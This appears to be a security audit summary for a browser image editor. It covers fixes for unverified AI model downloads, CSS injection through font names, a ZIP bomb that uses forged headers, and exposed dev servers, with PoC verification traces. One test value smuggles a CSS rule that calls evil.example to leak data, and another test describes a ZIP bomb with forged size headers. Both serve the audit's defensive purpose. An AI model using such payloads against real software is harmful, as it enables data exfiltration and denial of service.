# Security Summary

**Reviewed Files**: 7
**Issues Resolved**: 6

### Issues Resolved
| Area | File | Line | What Was Happening | Impact | Status | How It Was Fixed |
|---|---|---|---|---|---|---|
| Remote AI Model Integrity | `src/ai/aiModelManager.ts` | 62–108 | Models were downloaded from mutable `resolve/main/` branches without SHA-256 checksum verification before caching or running. | High | Fixed | Pinned all model repositories to immutable 40-char commit SHAs, enforced WebCrypto SHA-256 verification on both network downloads and Cache Storage reads, wrapped `@huggingface/transformers` `env.fetch` to verify fetched JSON/ONNX artifacts, and added optional `VITE_AI_MODEL_BASE_URL` self-hosting support. |
| Third-Party Dev CDN Execution | `src/ai/aiWorker.ts` | 9–66 | ONNX Runtime WASM/MJS runtime assets were loaded at runtime from `cdn.jsdelivr.net` using an unpinned `onnxruntime-web@1.31.0-dev` tag, bypassing SRI and breaking offline PWA usage. | High | Fixed | Upgraded `onnxruntime-web` to stable `1.31.1`, unified imports via `onnxruntime-web/webgpu`, configured `wasmPaths` to use Vite-bundled local same-origin `.wasm` / `.mjs` assets, and added Workbox `CacheFirst` runtime caching in `vite.config.ts`. |
| CSS Injection via Font Names | `src/utils/fonts.ts` | 125–350 | Untrusted custom font names from `.cami` manifests or stored browser metadata were interpolated unescaped into `<style>` `@font-face` rules and `FontFace` constructors, allowing CSS rule breakout and `url()` exfiltration. | High | Fixed | Added strict allowlist sanitization (`sanitizeFontFamilyName`, `isSafeFontFamilyName`), format allowlist validation, and base64-only font data URL checks (`isSafeFontDataUrl`) across font loading, stylesheet generation, and `.cami` manifest validation (`src/utils/projectFile.ts`). |
| Forged-Header ZIP Bomb Bypass | `src/utils/projectFile.ts` | 592–685 | `readZipEntryBytesSafe` relied on attacker-controlled ZIP `uncompressedSize` headers before invoking `zipEntry.async('uint8array')`, only checking actual bytes after full in-memory decompression. | Medium | Fixed | Switched entry extraction to JSZip `internalStream('uint8array')`, counting decoded bytes chunk-by-chunk against per-entry, archive-total, and compression-ratio thresholds and pausing/aborting immediately on limit breach. |
| Exposed Dev/Preview Server Binding | `vite.config.ts` | 12–135 | Vite `server` and `preview` unconditionally set `host: '0.0.0.0'` and `allowedHosts: true` (reinforced by `--host=0.0.0.0` in `package.json`), disabling DNS rebinding protection outside cloud preview containers. | Medium | Fixed | Defaulted local dev/preview binding to `127.0.0.1` with Vite's strict host checking, scoping `0.0.0.0` and explicit `allowedHosts` strictly to explicit `VITE_ALLOW_REMOTE_HOSTS=true` or container runtime hostnames (`NG_ALLOWED_HOSTS` / `APP_URL`). |
| Unused Dependencies & Transitive Risk | `package.json` | 16–39 | Unused packages (`@google/genai`, `express`, `dotenv`, `@types/express`) inflated dependency surface and pulled in a vulnerable `ws` version (`>=8.0.0 <8.23.0`). | Medium | Fixed | Removed unused dependencies and updated `bun.lock`, eliminating the transitive high-severity advisory in `ws`. |

### Safeguards Verified
| Area | File | How It's Protected |
|---|---|---|
| Project ZIP Path Traversal | `src/utils/projectFile.ts` | `assertSafeZipEntryPath` normalizes backslashes and rejects empty, absolute, drive-prefixed, null-byte, control-character, or `..` traversal paths before accessing entries. |
| Vector & Imported SVG Sanitization | `src/utils/svgSecurity.ts` | Strips `<script>`, `<foreignObject>`, event handler attributes, unsafe `href`/`xlink:href` schemes, and dangerous CSS rules (`@import`, `expression()`, external `url()`). |
| Layer Image & Pixel Budgets | `src/utils/projectFile.ts` | `inspectEncodedRasterHeader` validates magic bytes and image header dimensions against `maxImageDimension` and `maxPixelsPerSurface` prior to canvas decoding. |

## PoC Verification

### Unverified / Tampered AI Model Payload Rejection
#### Summary
| Field | Value |
|---|---|
| Issue Type | Remote Model Tampering / Missing Integrity Verification |
| Impact | High |
| Affected File | `src/ai/aiModelManager.ts:154-365` |
| Test Scenario | Serving tampered bytes (`[99, 100, 101]`) or tampered JSON (`{"tampered":true}`) from either Browser Cache Storage or `fetch` for a registered model URL. |

#### How It Was Fixed
Model URLs in `AI_MODEL_REGISTRY` are pinned to immutable 40-character commit hashes and carry known SHA-256 digests (`fileChecksums` / `sha256`). Both `fetchAndCacheOnnxModel` and `createVerifiedTransformersFetch` compute the SHA-256 digest via WebCrypto before caching or returning weights.

#### Step-by-Step Trace
| Step | What Happens in the Code | Outcome |
|---|---|---|
| 1 | `fetchAndCacheOnnxModel('lama-inpaint', ...)` reads cached response or fetches pinned commit URL | Payload enters verification |
| 2 | `verifyModelBytesSha256` computes actual SHA-256 via `crypto.subtle.digest('SHA-256', ...)` and compares against `meta.sha256` | Mismatch detected |
| 3 | Corrupted cache entry is deleted (`cache.delete`), `unmarkModelDownloaded` clears flag, and error is thrown without writing Cache Storage | **Handled Safely** |

#### Conclusion
**Fix Verified** - Corrupted or substituted AI weights cannot execute or persist in browser cache.

---

### CSS Injection via Malicious Custom Font Name in `.cami` Archive
#### Summary
| Field | Value |
|---|---|---|
| Issue Type | CSS Style Injection |
| Impact | High |
| Affected File | `src/utils/projectFile.ts:1071-1080` and `src/utils/fonts.ts:125-350` |
| Test Scenario | `.cami` manifest declaring `customFonts[0].name = "Evil'; } body { background: url(https://evil.example/leak); } /*"`. |

#### How It Was Fixed
`validateProjectManifest` enforces `isSafeFontFamilyName`, while `fonts.ts` sanitizes all font names through `sanitizeFontFamilyName` (allowlisting only letters, digits, spaces, `_`, `.`, `-`) and validates base64 font data URLs and CSS formats before generating `@font-face` or `FontFace` instances.

#### Step-by-Step Trace
| Step | What Happens in the Code | Outcome |
|---|---|---|
| 1 | Malicious `.cami` manifest is parsed inside `importCamaleonProject` | Reaches `validateProjectManifest` |
| 2 | `isSafeFontFamilyName(font.name)` rejects quotes, semicolons, braces, colons, slashes, and parentheses | Import throws validation error |
| 3 | Defense-in-depth `buildSafeFontFaceCss` and `registerCustomFontsInDocument` strip non-allowlisted chars and drop invalid `dataUrl` / `format` entries | **Handled Safely** |

#### Conclusion
**Fix Verified** - Malicious `.cami` manifests are rejected on import and injected `@font-face` CSS breakout rules cannot render.

---

### Streaming ZIP Bomb with Forged Small Header Metadata
#### Summary
| Field | Value |
|---|---|---|
| Issue Type | Denial of Service (Zip Bomb Bypass) |
| Impact | Medium |
| Affected File | `src/utils/projectFile.ts:615-688` |
| Test Scenario | DEFLATE-compressed 200 KB entry inside `.cami` whose local file header and central directory `uncompressedSize` bytes are forged to `12`, imported with `maxEntryBytes: 65536`. |

#### How It Was Fixed
`readZipEntryBytesSafe` reads entries via JSZip `internalStream('uint8array')` and tracks `entryLoadedBytes` incrementally on each emitted `'data'` chunk, calling `stream.pause()`, clearing buffered chunks, and rejecting as soon as decompressed bytes exceed entry, archive, or ratio thresholds.

#### Step-by-Step Trace
| Step | What Happens in the Code | Outcome |
|---|---|---|
| 1 | Forged ZIP header passes static pre-check (`12 <= maxEntryBytes`) | Reaches streaming reader |
| 2 | `'data'` listener accumulates `entryLoadedBytes` across decompressed chunks until `entryLoadedBytes > maxBytes` | `fail()` triggers `stream.pause()` |
| 3 | Chunk buffer is cleared (`chunks.length = 0`) and `importCamaleonProject` rejects immediately | **Handled Safely** |

#### Conclusion
**Fix Verified** - Forged ZIP header sizes can no longer delay aborting oversized decompression streams.
